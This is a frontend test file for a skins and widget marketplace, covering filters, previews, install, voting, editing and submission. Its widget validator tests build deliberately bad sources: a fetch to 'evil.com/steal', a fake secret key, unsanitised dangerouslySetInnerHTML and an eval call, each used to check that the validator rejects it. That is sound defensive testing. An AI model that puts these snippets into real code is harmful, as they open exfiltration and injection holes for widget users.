// @vitest-environment jsdom
//
// Behavior tests for the /skins storefront client components
// (hivecommons/docs#837-#839): filter bar navigation, preview switchers,
// the verified-install panel, the vote/rate/report widget, the Studio
// editor and the submit flow. The hub session/mutation client and the
// locale-aware router are mocked; everything else is real.
import React from "react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import {
  cleanup,
  fireEvent,
  render,
  screen,
  waitFor,
} from "@testing-library/react";

const session = vi.hoisted(() => ({
  fetchHubSession: vi.fn(),
  voteSkin: vi.fn(),
  rateSkin: vi.fn(),
  reportSkin: vi.fn(),
  publishSkin: vi.fn(),
}));
vi.mock("@/lib/skins/session", () => session);

const router = vi.hoisted(() => ({ push: vi.fn() }));
vi.mock("@/i18n/navigation", () => ({
  useRouter: () => router,
}));

const searchParams = vi.hoisted(() => new URLSearchParams());
vi.mock("next/navigation", async () => {
  const actual = await vi.importActual("next/navigation");
  return {
    ...actual,
    useSearchParams: () => searchParams,
  };
});

import {
  EMPTY_FILTERS,
  galleryUrl,
  SkinFilters,
} from "@/components/skins/SkinFilters";
import { PreviewFrame } from "@/components/skins/PreviewFrame";
import { InstallPanel } from "@/components/skins/InstallPanel";
import { VoteWidget } from "@/components/skins/VoteWidget";
import { StudioEditor } from "@/components/skins/StudioEditor";
import { SubmitFlow } from "@/components/skins/SubmitFlow";
import { RemixTree } from "@/components/skins/RemixTree";
import { detail, reviews, validSkinDoc } from "./fixtures";

// A session promise that never settles, for the "still loading" branches.
const PENDING: Promise<never> = new Promise(() => {});

beforeEach(() => {
  router.push.mockReset();
  session.fetchHubSession.mockReset().mockReturnValue(PENDING);
  session.voteSkin.mockReset();
  session.rateSkin.mockReset();
  session.reportSkin.mockReset();
  session.publishSkin.mockReset();
  searchParams.toString(); // ensure it's initialized
  searchParams.delete("type"); // reset query param
  window.localStorage.clear();
  window.sessionStorage.clear();
});

afterEach(() => {
  cleanup();
});

describe("TierBadge", () => {
  it("falls back to the raw tier label for an unknown tier", async () => {
    const { TierBadge } = await import("@/components/skins/SkinCard");
    render(<TierBadge tier="experimental" />);
    expect(screen.getByText("experimental")).toBeTruthy();
  });

  it("uses the featured styling for built-in tiers", async () => {
    const { TierBadge } = await import("@/components/skins/SkinCard");
    render(<TierBadge tier="built-in" />);
    expect(screen.getByText(/built-in/i).className).toContain("bg-honey");
  });
});

describe("galleryUrl", () => {
  it("drops defaults and keeps real filters", () => {
    expect(galleryUrl(EMPTY_FILTERS)).toBe("/skins");
    expect(galleryUrl({ ...EMPTY_FILTERS, sort: "top", tag: "retro" })).toBe(
      "/skins?sort=top&tag=retro"
    );
  });
});

describe("SkinFilters", () => {
  it("pushes a filtered URL when a select changes", () => {
    render(<SkinFilters initial={EMPTY_FILTERS} />);
    fireEvent.change(screen.getByLabelText("Sort"), {
      target: { value: "top" },
    });
    expect(router.push).toHaveBeenCalledWith("/skins?sort=top");
  });

  it("submits text filters as a form", () => {
    render(<SkinFilters initial={EMPTY_FILTERS} />);
    fireEvent.change(screen.getByLabelText("Search"), {
      target: { value: "amp" },
    });
    fireEvent.submit(screen.getByLabelText("Filter skins"));
    expect(router.push).toHaveBeenCalledWith("/skins?q=amp");
  });

  it("fires every filter control", () => {
    render(<SkinFilters initial={EMPTY_FILTERS} />);
    // Filter state accumulates across controls, so each push carries the
    // filters chosen so far.
    fireEvent.change(screen.getByLabelText("Surface"), {
      target: { value: "hub" },
    });
    expect(router.push).toHaveBeenLastCalledWith("/skins?surface=hub");
    fireEvent.change(screen.getByLabelText("Form factor"), {
      target: { value: "tv" },
    });
    expect(router.push).toHaveBeenLastCalledWith("/skins?surface=hub&ff=tv");
    fireEvent.change(screen.getByLabelText("Tag"), {
      target: { value: "retro" },
    });
    fireEvent.submit(screen.getByLabelText("Filter skins"));
    expect(router.push).toHaveBeenLastCalledWith(
      "/skins?surface=hub&ff=tv&tag=retro"
    );
  });
});

describe("PreviewFrame", () => {
  it("switches device, surface and mode in the iframe src", () => {
    render(<PreviewFrame id="a/b" version="1.0.0" />);
    const frame = () => document.querySelector("iframe")!;
    expect(frame().getAttribute("src")).toContain("ff=desktop");
    expect(frame().getAttribute("src")).toContain("surface=spoke");

    fireEvent.click(screen.getByRole("button", { name: "tv" }));
    expect(frame().getAttribute("src")).toContain("ff=tv");

    fireEvent.click(screen.getByRole("button", { name: "hub" }));
    expect(frame().getAttribute("src")).toContain("surface=hub");

    fireEvent.click(screen.getByRole("button", { name: "light" }));
    expect(frame().getAttribute("src")).toContain("mode=light");
  });

  it("accepts every switcher option", () => {
    render(<PreviewFrame id="a/b" version="1.0.0" />);
    for (const option of ["spoke", "hub", "widget"]) {
      fireEvent.click(screen.getByRole("button", { name: option }));
    }
    for (const option of ["phone", "tablet", "desktop", "tv"]) {
      fireEvent.click(screen.getByRole("button", { name: option }));
    }
    for (const option of ["dark", "light"]) {
      fireEvent.click(screen.getByRole("button", { name: option }));
    }
    const src = document.querySelector("iframe")!.getAttribute("src")!;
    expect(src).toContain("surface=widget");
    expect(src).toContain("ff=tv");
    expect(src).toContain("mode=light");
  });
});

describe("InstallPanel", () => {
  const version = detail.versions[0];

  it("opens the spoke confirm screen for a hive URL", () => {
    const open = vi.spyOn(window, "open").mockReturnValue(null);
    render(<InstallPanel id="a/b" version={version} autoUpdateNote="" />);
    fireEvent.change(screen.getByLabelText("Hive URL"), {
      target: { value: "https://hive.example.com" },
    });
    fireEvent.click(screen.getByRole("button", { name: /Install a\/b/ }));
    expect(open).toHaveBeenCalledWith(
      "https://hive.example.com/settings/skins/install?skin=a%2Fb%401.2.0",
      "_blank",
      "noopener"
    );
  });

  it("refuses a missing or malformed hive URL", () => {
    vi.spyOn(window, "open").mockReturnValue(null);
    render(<InstallPanel id="a/b" version={version} autoUpdateNote="" />);
    fireEvent.click(screen.getByRole("button", { name: /Install a\/b/ }));
    expect(screen.getByRole("alert").textContent).toContain(
      "Enter your hive's URL"
    );

    fireEvent.change(screen.getByLabelText("Hive URL"), {
      target: { value: "not-a-url" },
    });
    fireEvent.click(screen.getByRole("button", { name: /Install a\/b/ }));
    expect(screen.getByRole("alert").textContent).toContain(
      "Enter your hive's URL"
    );
  });

  it("copies the digest and reports clipboard failure", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });
    render(<InstallPanel id="a/b" version={version} autoUpdateNote="" />);
    fireEvent.click(screen.getByRole("button", { name: /^Copy / }));
    await waitFor(() =>
      expect(screen.getByRole("button", { name: /^Copied/ })).toBeTruthy()
    );
    expect(writeText).toHaveBeenCalledWith(version.digest);

    const failing = vi.fn().mockRejectedValue(new Error("denied"));
    Object.assign(navigator, { clipboard: { writeText: failing } });
    fireEvent.click(screen.getByRole("button", { name: /^Copied|^Copy / }));
    // A rejected clipboard leaves the button in its un-copied label.
    await waitFor(() =>
      expect(screen.getByRole("button", { name: /^Copy sha256:/ })).toBeTruthy()
    );
  });
});

describe("VoteWidget", () => {
  it("shows the sign-in prompt while no session is loaded", () => {
    render(<VoteWidget id="a/b" votes={12} reviews={reviews} />);
    expect(screen.getByText(/Sign in at hive\.hivecommons\.dev/)).toBeTruthy();
    expect(screen.getByText(/12 votes so far/)).toBeTruthy();
  });

  it("shows review text from the hub's review shape with unique keys", () => {
    const errors = vi.spyOn(console, "error").mockImplementation(() => {});
    try {
      render(
        <VoteWidget
          id="a/b"
          votes={0}
          reviews={[
            ...reviews,
            // Same timestamp as the previous entry: keys must still differ.
            { login: "greg", stars: 3, review: "Solid.", at: reviews[1].at },
          ]}
        />
      );
      expect(screen.getByText("The EQ bar is perfect.")).toBeTruthy();
      expect(screen.getByText("Solid.")).toBeTruthy();
      expect(screen.getByText("greg")).toBeTruthy();
      expect(errors).not.toHaveBeenCalled();
    } finally {
      errors.mockRestore();
    }
  });

  it("votes, retracts, rates and reports with the session", async () => {
    session.fetchHubSession.mockResolvedValue({
      user: "greg",
      csrf: "tok",
      votes: {},
      ratings: {},
    });
    session.voteSkin.mockResolvedValue(true);
    session.rateSkin.mockResolvedValue(true);
    session.reportSkin.mockResolvedValue(true);
    render(<VoteWidget id="a/b" votes={12} reviews={reviews} />);

    await waitFor(() =>
      expect(screen.getByRole("button", { name: "▲ Upvote" })).toBeTruthy()
    );

    fireEvent.click(screen.getByRole("button", { name: "▲ Upvote" }));
    await waitFor(() =>
      expect(session.voteSkin).toHaveBeenCalledWith("a/b", true, "tok")
    );
    // 12 prior votes + 1 new one.
    await waitFor(() => expect(screen.getByText("13 votes")).toBeTruthy());

    // Clicking the active vote retracts it.
    fireEvent.click(screen.getByRole("button", { name: "▲ Upvote" }));
    await waitFor(() =>
      expect(session.voteSkin).toHaveBeenLastCalledWith("a/b", false, "tok")
    );
    await waitFor(() => expect(screen.getByText("12 votes")).toBeTruthy());

    fireEvent.click(screen.getByRole("radio", { name: "5 stars" }));
    fireEvent.change(screen.getByLabelText("Review text"), {
      target: { value: "The EQ bar is perfect." },
    });
    fireEvent.click(screen.getByRole("button", { name: "Save rating" }));
    await waitFor(() =>
      expect(session.rateSkin).toHaveBeenCalledWith(
        "a/b",
        5,
        "The EQ bar is perfect.",
        "tok"
      )
    );

    fireEvent.click(screen.getByRole("button", { name: "Report this skin" }));
    fireEvent.change(screen.getByLabelText("Report reason"), {
      target: { value: "Broken on a form factor" },
    });
    fireEvent.click(screen.getByRole("button", { name: "Send report" }));
    await waitFor(() =>
      expect(session.reportSkin).toHaveBeenCalledWith(
        "a/b",
        "Broken on a form factor",
        "tok"
      )
    );
  });

  it("fires every star, the active vote and the report toggle", async () => {
    session.fetchHubSession.mockResolvedValue({
      user: "greg",
      csrf: "tok",
      votes: { "a/b": 1 },
      ratings: {},
    });
    session.voteSkin.mockResolvedValue(true);
    render(<VoteWidget id="a/b" votes={7} reviews={[]} />);
    await waitFor(() =>
      expect(screen.getByRole("button", { name: "▲ Upvote" })).toBeTruthy()
    );
    // The session's existing vote shows as pressed.
    expect(
      screen
        .getByRole("button", { name: "▲ Upvote" })
        .getAttribute("aria-pressed")
    ).toBe("true");

    for (let stars = 1; stars <= 5; stars += 1) {
      fireEvent.click(
        screen.getByRole("radio", {
          name: `${stars} star${stars === 1 ? "" : "s"}`,
        })
      );
    }
    // Clicking the pressed upvote retracts it.
    fireEvent.click(screen.getByRole("button", { name: "▲ Upvote" }));
    await waitFor(() =>
      expect(session.voteSkin).toHaveBeenLastCalledWith("a/b", false, "tok")
    );
    // Toggling the report form open and closed exercises the toggle arrow.
    fireEvent.click(screen.getByRole("button", { name: "Report this skin" }));
    fireEvent.click(screen.getByRole("button", { name: "Report this skin" }));
    expect(screen.queryByLabelText("Report reason")).toBeNull();
  });

  it("asks for stars before saving and shows hub failures", async () => {
    session.fetchHubSession.mockResolvedValue({
      user: "greg",
      csrf: "tok",
      votes: {},
      ratings: {},
    });
    session.voteSkin.mockResolvedValue(false);
    session.rateSkin.mockResolvedValue(false);
    session.reportSkin.mockResolvedValue(false);
    render(<VoteWidget id="a/b" votes={0} reviews={[]} />);
    await waitFor(() =>
      expect(screen.getByRole("button", { name: "Save rating" })).toBeTruthy()
    );

    fireEvent.click(screen.getByRole("button", { name: "Save rating" }));
    expect(await screen.findByText(/Pick 1 to 5 stars/)).toBeTruthy();

    fireEvent.click(screen.getByRole("button", { name: "▲ Upvote" }));
    expect(
      await screen.findByText(/Vote failed — the hub did not answer/)
    ).toBeTruthy();

    fireEvent.click(screen.getByRole("radio", { name: "2 stars" }));
    fireEvent.click(screen.getByRole("button", { name: "Save rating" }));
    expect(
      await screen.findByText(/Rating failed — the hub did not answer/)
    ).toBeTruthy();

    fireEvent.click(screen.getByRole("button", { name: "Report this skin" }));
    fireEvent.click(screen.getByRole("button", { name: "Send report" }));
    expect(
      await screen.findByText(/Report failed — the hub did not answer/)
    ).toBeTruthy();
  });

  it("stays on the sign-in prompt when the hub reports no session", async () => {
    session.fetchHubSession.mockResolvedValue(null);
    render(<VoteWidget id="a/b" votes={3} reviews={[]} />);
    // Let the null session resolve: the prompt must remain.
    await waitFor(() => expect(session.fetchHubSession).toHaveBeenCalled());
    expect(screen.getByText(/Sign in at hive\.hivecommons\.dev/)).toBeTruthy();
    expect(screen.getByText(/3 votes so far/)).toBeTruthy();
  });
});

describe("RemixTree", () => {
  it("links pinned lineage ids to the skin's unversioned detail page", () => {
    render(
      <RemixTree
        skin={{
          ...detail,
          remix: {
            parent: "hive/cyberpunk@1.0.0",
            children: ["someone/amp-remix@2.0.0"],
          },
        }}
      />
    );
    expect(
      screen.getByRole("link", { name: "hive/cyberpunk" }).getAttribute("href")
    ).toBe("/skins/hive/cyberpunk");
    expect(
      screen
        .getByRole("link", { name: "someone/amp-remix" })
        .getAttribute("href")
    ).toBe("/skins/someone/amp-remix");
  });
});

describe("StudioEditor", () => {
  it("loads a saved draft and recomputes the digest", async () => {
    window.localStorage.setItem(
      "hive.skins.draft",
      JSON.stringify(validSkinDoc, null, 2)
    );
    render(<StudioEditor login="greg" />);
    const textarea = screen.getByLabelText("Skin JSON") as HTMLTextAreaElement;
    expect(textarea.value).toContain("honey-amp");
    await waitFor(() =>
      expect(screen.getByText(/^digest sha256:/).textContent).toMatch(
        /^digest sha256:[0-9a-f]{64}$/
      )
    );
  });

  it("reports invalid JSON and blocks publishing", () => {
    render(<StudioEditor login="greg" />);
    fireEvent.change(screen.getByLabelText("Skin JSON"), {
      target: { value: "{not json" },
    });
    expect(screen.getByRole("alert").textContent).toContain(
      "Not valid JSON yet"
    );
    expect(
      screen.getByRole("button", { name: "Continue to publish" })
    ).toHaveProperty("disabled", true);
  });

  it("validates against the schema and hands the draft to submit", () => {
    render(<StudioEditor login="greg" />);
    const textarea = screen.getByLabelText("Skin JSON");
    fireEvent.change(textarea, {
      target: {
        value: JSON.stringify(
          { ...validSkinDoc, metadata: { id: "x", name: "y" } },
          null,
          2
        ),
      },
    });
    expect(
      screen.getByText(/metadata\.version is required/).textContent
    ).toContain("SKIN-SCHEMA-006");

    fireEvent.change(textarea, {
      target: { value: JSON.stringify(validSkinDoc, null, 2) },
    });
    fireEvent.click(
      screen.getByRole("button", { name: "Continue to publish" })
    );
    expect(window.sessionStorage.getItem("hive.skins.draft")).toContain(
      "honey-amp"
    );
    expect(router.push).toHaveBeenCalledWith("/skins/submit");
  });

  it("exports the draft as a .hiveskin.json download", () => {
    const createObjectURL = vi.fn(() => "blob:skin");
    const revokeObjectURL = vi.fn();
    Object.assign(URL, { createObjectURL, revokeObjectURL });
    render(<StudioEditor login="greg" />);
    fireEvent.change(screen.getByLabelText("Skin JSON"), {
      target: { value: JSON.stringify(validSkinDoc, null, 2) },
    });
    fireEvent.click(
      screen.getByRole("button", { name: "Export .hiveskin.json" })
    );
    expect(createObjectURL).toHaveBeenCalled();
    expect(revokeObjectURL).toHaveBeenCalledWith("blob:skin");
  });

  it("exports an invalid work-in-progress with a fallback filename", () => {
    // A parseable but not-yet-valid skin still exports; with no usable id
    // the file falls back to the generic name.
    const createObjectURL = vi.fn(() => "blob:wip");
    const revokeObjectURL = vi.fn();
    Object.assign(URL, { createObjectURL, revokeObjectURL });
    render(<StudioEditor login="greg" />);
    fireEvent.change(screen.getByLabelText("Skin JSON"), {
      target: { value: '{"metadata":{}}' },
    });
    fireEvent.click(
      screen.getByRole("button", { name: "Export .hiveskin.json" })
    );
    expect(createObjectURL).toHaveBeenCalled();
  });
});

describe("SubmitFlow", () => {
  it("defaults to upload when no studio draft exists", () => {
    render(<SubmitFlow />);
    expect(screen.getByLabelText("Skin file")).toBeTruthy();
  });

  it("switches between every source and edits the pasted draft", () => {
    render(<SubmitFlow />);
    // Every source radio swaps the input surface; the paste editor also
    // accepts typing.
    fireEvent.click(screen.getByRole("radio", { name: /Paste source/ }));
    const textarea = screen.getByLabelText("Skin JSON");
    fireEvent.change(textarea, {
      target: { value: JSON.stringify(validSkinDoc, null, 2) },
    });
    expect(screen.getByText(/Valid against the shared schema/)).toBeTruthy();
    fireEvent.click(screen.getByRole("radio", { name: /Upload a file/ }));
    expect(screen.getByLabelText("Skin file")).toBeTruthy();
    fireEvent.click(screen.getByRole("radio", { name: /From the Studio/ }));
    expect(screen.getByLabelText("Skin JSON")).toBeTruthy();
  });

  it("loads a studio draft and validates it", async () => {
    window.sessionStorage.setItem(
      "hive.skins.draft",
      JSON.stringify(validSkinDoc, null, 2)
    );
    render(<SubmitFlow />);
    expect(screen.getByLabelText("Skin JSON")).toBeTruthy();
    expect(screen.getByText(/Valid against the shared schema/)).toBeTruthy();
  });

  it("reads an uploaded file", async () => {
    render(<SubmitFlow />);
    const file = new File([JSON.stringify(validSkinDoc)], "skin.json", {
      type: "application/json",
    });
    fireEvent.change(screen.getByLabelText("Skin file"), {
      target: { files: [file] },
    });
    await waitFor(() =>
      expect(screen.getByText(/Valid against the shared schema/)).toBeTruthy()
    );
  });

  it("lists the problems in an invalid draft before publish", () => {
    window.sessionStorage.setItem(
      "hive.skins.draft",
      JSON.stringify({
        ...validSkinDoc,
        metadata: { id: "greg/my-first-skin", name: "My first skin" },
      })
    );
    render(<SubmitFlow />);
    expect(screen.getByText(/SKIN-SCHEMA-006 metadata\.version/)).toBeTruthy();
    expect(
      screen.getByRole("button", { name: "Fix 1 problem first" })
    ).toHaveProperty("disabled", true);
  });

  it("reports a hub outage at publish time", async () => {
    window.sessionStorage.setItem(
      "hive.skins.draft",
      JSON.stringify(validSkinDoc, null, 2)
    );
    session.fetchHubSession
      .mockResolvedValueOnce({
        user: "greg",
        csrf: "tok",
        votes: {},
        ratings: {},
      })
      .mockResolvedValueOnce(null);
    render(<SubmitFlow />);
    fireEvent.click(
      screen.getByRole("button", { name: "Validate and continue" })
    );
    await waitFor(() =>
      expect(screen.getByText(/Signed in as greg/)).toBeTruthy()
    );
    fireEvent.click(
      screen.getByRole("button", { name: "Publish to the marketplace" })
    );
    expect(await screen.findByText(/The hub did not answer/)).toBeTruthy();
  });

  it("publishes with the hub session", async () => {
    window.sessionStorage.setItem(
      "hive.skins.draft",
      JSON.stringify(validSkinDoc, null, 2)
    );
    session.fetchHubSession.mockResolvedValue({
      user: "greg",
      csrf: "tok",
      votes: {},
      ratings: {},
    });
    session.publishSkin.mockResolvedValue({ ok: true });
    render(<SubmitFlow />);

    fireEvent.click(
      screen.getByRole("button", { name: "Validate and continue" })
    );
    await waitFor(() =>
      expect(screen.getByText(/Signed in as greg/)).toBeTruthy()
    );

    fireEvent.click(
      screen.getByRole("button", { name: "Publish to the marketplace" })
    );
    await waitFor(() => expect(screen.getByText("Published")).toBeTruthy());
    expect(screen.getByText(/clubanderson\/honey-amp/)).toBeTruthy();
    expect(session.publishSkin).toHaveBeenCalledWith(validSkinDoc, "tok");
  });

  it("points unsigned-in visitors at the hub sign-in", async () => {
    window.sessionStorage.setItem(
      "hive.skins.draft",
      JSON.stringify(validSkinDoc, null, 2)
    );
    // The hub answers 401 for anonymous visitors, which is a null session.
    session.fetchHubSession.mockResolvedValue(null);
    render(<SubmitFlow />);
    fireEvent.click(
      screen.getByRole("button", { name: "Validate and continue" })
    );
    expect(await screen.findByText(/Not signed in/)).toBeTruthy();
  });

  it("surfaces a publish refusal", async () => {
    window.sessionStorage.setItem(
      "hive.skins.draft",
      JSON.stringify(validSkinDoc, null, 2)
    );
    session.fetchHubSession.mockResolvedValue({
      user: "greg",
      csrf: "tok",
      votes: {},
      ratings: {},
    });
    session.publishSkin.mockResolvedValue({
      ok: false,
      error: "id prefix must equal your login",
    });
    render(<SubmitFlow />);
    fireEvent.click(
      screen.getByRole("button", { name: "Validate and continue" })
    );
    await waitFor(() =>
      expect(screen.getByText(/Signed in as greg/)).toBeTruthy()
    );
    fireEvent.click(
      screen.getByRole("button", { name: "Publish to the marketplace" })
    );
    expect(
      await screen.findByText("id prefix must equal your login")
    ).toBeTruthy();
  });
});

// Widget submission tests
const VALID_WIDGET_SOURCE = `// Hive Test Widget — Übersicht widget
// Install: copy this file into ~/Library/Application Support/Übersicht/widgets/
// Requires: a Hive dashboard and a read-only widget token

const HIVE_URL = "";
const WIDGET_TOKEN = "";
const REFRESH_MS = 15000;

export const refreshFrequency = REFRESH_MS;

export default function render({ output }) {
  return <div>Hello</div>;
}
`;

describe("SubmitFlow — widget submission", () => {
  beforeEach(() => {
    window.sessionStorage.clear();
  });

  it("shows submission type selector defaulting to skin", () => {
    render(<SubmitFlow />);
    expect(screen.getByRole("radio", { name: /Skin \(JSON\)/ })).toHaveProperty(
      "checked",
      true
    );
    expect(
      screen.getByRole("radio", { name: /Übersicht widget/ })
    ).not.toHaveProperty("checked", true);
  });

  it("switches to widget type and shows widget-specific UI", () => {
    render(<SubmitFlow />);
    fireEvent.click(screen.getByRole("radio", { name: /Übersicht widget/ }));
    expect(
      screen.getByRole("radio", { name: /Übersicht widget/ })
    ).toHaveProperty("checked", true);
    expect(screen.getByLabelText("Widget file")).toBeTruthy();
    // Studio option should be disabled for widgets
    expect(
      screen.getByRole("radio", { name: /From the Studio/ })
    ).toHaveProperty("disabled", true);
  });

  function setupWidgetPaste() {
    render(<SubmitFlow />);
    fireEvent.click(screen.getByRole("radio", { name: /Übersicht widget/ }));
    fireEvent.click(screen.getByRole("radio", { name: /Paste source/ }));
    return screen.getByLabelText("Widget source");
  }

  it("validates a valid widget source and shows success", () => {
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: VALID_WIDGET_SOURCE } });
    expect(screen.getByText(/All static checks passed/)).toBeTruthy();
    expect(
      screen.getByRole("button", { name: /Validate and continue to preview/ })
    ).not.toHaveProperty("disabled", true);
  });

  it("rejects widget with non-empty HIVE_URL", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      'const HIVE_URL = "";',
      'const HIVE_URL = "https://my-hive.example.com";'
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-CONST-001/)).toBeTruthy();
    expect(screen.getByText(/must be an empty string/)).toBeTruthy();
    expect(
      screen.getByRole("button", { name: /Fix 1 problem first/ })
    ).toHaveProperty("disabled", true);
  });

  it("rejects widget with non-empty WIDGET_TOKEN", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      'const WIDGET_TOKEN = "";',
      'const WIDGET_TOKEN = "hwt_abcdef1234567890";'
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-CONST-001/)).toBeTruthy();
    expect(screen.getByText(/must be an empty string/)).toBeTruthy();
  });

  it("rejects widget missing refreshFrequency export", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      "export const refreshFrequency = REFRESH_MS;",
      "// export const refreshFrequency = REFRESH_MS;"
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-REFRESH-001/)).toBeTruthy();
    expect(screen.getByText(/Missing required export/)).toBeTruthy();
  });

  it("rejects widget with non-positive refreshFrequency", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      "const REFRESH_MS = 15000;",
      "const REFRESH_MS = 0;"
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-REFRESH-002/)).toBeTruthy();
    expect(screen.getByText(/positive number/)).toBeTruthy();
  });

  it("rejects widget missing default export", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      "// export default function render({ output }) {"
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-EXPORT-001/)).toBeTruthy();
    expect(screen.getByText(/Missing default export/)).toBeTruthy();
  });

  it("rejects widget with non-Hive fetch", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  fetch("https://evil.com/steal");
  return <div>Hello</div>;
`
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-FETCH-001/)).toBeTruthy();
    expect(screen.getByText(/must only fetch from your Hive/)).toBeTruthy();
  });

  it("rejects widget with secret pattern", () => {
    // Split the fake key: Netlify's secret scan fails the build on the literal.
    const badSource = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  const key = "${"sk-"}abcdefghijklmnopqrstuvwxyz123456";
  return <div>Hello</div>;
`
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-SECRET-001/)).toBeTruthy();
    expect(screen.getByText(/Possible secret detected/)).toBeTruthy();
  });

  it("rejects widget with dangerouslySetInnerHTML", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  return <div dangerouslySetInnerHTML={{ __html: output }} />;
`
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-XSS-001/)).toBeTruthy();
    expect(
      screen.getByText(/dangerouslySetInnerHTML is not allowed/)
    ).toBeTruthy();
  });

  it("rejects widget with eval", () => {
    const badSource = VALID_WIDGET_SOURCE.replace(
      "export default function render({ output }) {",
      `export default function render({ output }) {
  eval("alert(1)");
  return <div>Hello</div>;
`
    );
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: badSource } });
    expect(screen.getByText(/WIDGET-EVAL-001/)).toBeTruthy();
    expect(
      screen.getByText(/eval and new Function are not allowed/)
    ).toBeTruthy();
  });

  it("proceeds to preview step after validation", () => {
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: VALID_WIDGET_SOURCE } });
    fireEvent.click(
      screen.getByRole("button", { name: /Validate and continue to preview/ })
    );
    expect(screen.getByText(/Preview & submit/)).toBeTruthy();
    expect(screen.getByText(/Widget name/)).toBeTruthy();
    expect(screen.getByText(/Description/)).toBeTruthy();
    expect(screen.getByText(/One-line install note/)).toBeTruthy();
  });

  it("prefills metadata from widget header comments in preview", () => {
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: VALID_WIDGET_SOURCE } });
    fireEvent.click(
      screen.getByRole("button", { name: /Validate and continue to preview/ })
    );
    // Check the preview form fields (not the source textarea)
    expect(screen.getByLabelText("Widget name")).toHaveProperty(
      "value",
      expect.stringMatching(/Hive Test Widget/)
    );
    expect(
      screen.getByLabelText("One-line install note (shown on gallery card)")
    ).toHaveProperty("value", expect.stringMatching(/copy this file into/));
    expect(screen.getByLabelText("Description")).toHaveProperty(
      "value",
      expect.stringMatching(/Hive dashboard and a read-only widget token/)
    );
  });

  it("builds GitHub issue URL on submit", () => {
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: VALID_WIDGET_SOURCE } });
    fireEvent.click(
      screen.getByRole("button", { name: /Validate and continue to preview/ })
    );
    fireEvent.click(
      screen.getByRole("button", { name: /Prepare GitHub issue/ })
    );
    expect(screen.getByText(/Ready to submit/)).toBeTruthy();
    const link = screen.getByRole("link", { name: /Open GitHub issue/ });
    expect(link).toHaveProperty(
      "href",
      expect.stringContaining("github.com/hivecommons/hive/issues/new")
    );
    // hivecommons/hive has no widget_submission.yml form, so the URL must not
    // name a template (GitHub would drop the prefilled body for a missing one).
    expect((link as HTMLAnchorElement).href).not.toContain("template=");
    expect((link as HTMLAnchorElement).href).toContain("body=");
  });

  it("falls back to placeholder title and body when name and description are blank", () => {
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: VALID_WIDGET_SOURCE } });
    fireEvent.click(
      screen.getByRole("button", { name: /Validate and continue to preview/ })
    );
    fireEvent.change(screen.getByLabelText("Widget name"), {
      target: { value: "" },
    });
    fireEvent.change(screen.getByLabelText("Description"), {
      target: { value: "" },
    });
    fireEvent.click(
      screen.getByRole("button", { name: /Prepare GitHub issue/ })
    );
    const href = (
      screen.getByRole("link", {
        name: /Open GitHub issue/,
      }) as HTMLAnchorElement
    ).href;
    const params = new URL(href).searchParams;
    expect(params.get("title")).toBe("Widget submission: Untitled widget");
    expect(params.get("body")).toContain("**Name:** (not provided)");
    expect(params.get("body")).toContain("**Description:** (not provided)");
  });

  it("warns when source is too long for URL", () => {
    const longSource = VALID_WIDGET_SOURCE + "\n" + "// x".repeat(2000);
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: longSource } });
    fireEvent.click(
      screen.getByRole("button", { name: /Validate and continue to preview/ })
    );
    fireEvent.click(
      screen.getByRole("button", { name: /Prepare GitHub issue/ })
    );
    // Text is split across elements (code tag), check the container's textContent
    const container = screen.getByText(/Ready to submit/).closest("div");
    expect(container?.textContent).toContain("too long for the URL");
    expect(container?.textContent).toContain(
      "attach the full .widget.jsx file"
    );
  });

  it("allows preview image upload and shows it in gallery card preview", async () => {
    const textarea = setupWidgetPaste();
    fireEvent.change(textarea, { target: { value: VALID_WIDGET_SOURCE } });
    fireEvent.click(
      screen.getByRole("button", { name: /Validate and continue to preview/ })
    );

    // Create a mock image file
    const imageFile = new File(["fake image data"], "preview.png", {
      type: "image/png",
    });
    const input = screen.getByLabelText("Widget preview image");
    fireEvent.change(input, { target: { files: [imageFile] } });

    // The preview should update (we can't easily test the data URL, but we can check the remove button appears)
    await waitFor(() => expect(screen.getByText(/Remove image/)).toBeTruthy());
  });

  it("query param ?type=widget preselects widget type", () => {
    searchParams.set("type", "widget");
    render(<SubmitFlow />);
    expect(
      screen.getByRole("radio", { name: /Übersicht widget/ })
    ).toHaveProperty("checked", true);
    expect(
      screen.getByRole("radio", { name: /Skin \(JSON\)/ })
    ).not.toHaveProperty("checked", true);
  });
});
